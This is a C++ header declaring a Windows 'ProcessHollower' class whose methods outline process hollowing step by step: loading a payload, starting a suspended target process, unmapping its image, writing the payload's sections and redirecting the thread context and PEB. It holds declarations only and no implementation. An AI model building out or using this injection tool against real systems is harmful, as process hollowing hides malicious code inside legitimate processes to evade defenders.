#pragma once

#include <windows.h>
#include <winternl.h>

// Typedefs globales para funciones NTDLL
typedef NTSTATUS (WINAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);
typedef NTSTATUS (WINAPI *pNtQueryInformationProcess)(HANDLE, ULONG, PVOID, ULONG, PULONG);
#include <string>
#include <vector>


class ProcessHollower {
private:
    HANDLE hProcess;
    HANDLE hThread;
    BYTE* payloadBuffer;
    DWORD payloadSize;
    // Headers PE
    PIMAGE_DOS_HEADER dosHeader;
    PIMAGE_NT_HEADERS ntHeaders;
    PIMAGE_SECTION_HEADER firstSection;
    // Métodos internos
    bool ReadPayload(const std::string& payloadPath);
    bool CreateSuspendedProcess(const std::string& targetPath);
    bool ParsePEHeaders();
    bool UnmapOriginalImage(PVOID& imageBase);
    bool AllocateNewMemory(PVOID& imageBase, SIZE_T size);
    bool WriteSections(PVOID imageBase);
    bool UpdateThreadContext(PVOID imageBase);
    bool UpdatePEB(PVOID imageBase);
    // Funciones NTDLL (renombradas para evitar conflicto)
    pNtUnmapViewOfSection NtUnmapViewOfSection_;
    pNtQueryInformationProcess NtQueryInformationProcess_;
    bool initialized;
    
public:
    ProcessHollower();
    ~ProcessHollower();
    
    // Método principal
    bool HollowProcess(const std::string& targetPath, const std::string& payloadPath);
    
    // Métodos auxiliares
    static std::string CreatePayloadCopy();
    static bool CleanupPayload(const std::string& payloadPath);
    
    // Getters
    DWORD GetProcessId() const;
    DWORD GetThreadId() const;
    bool IsSuccess() const;
    
private:
    ProcessHollower(const ProcessHollower&) = delete;
    ProcessHollower& operator=(const ProcessHollower&) = delete;
};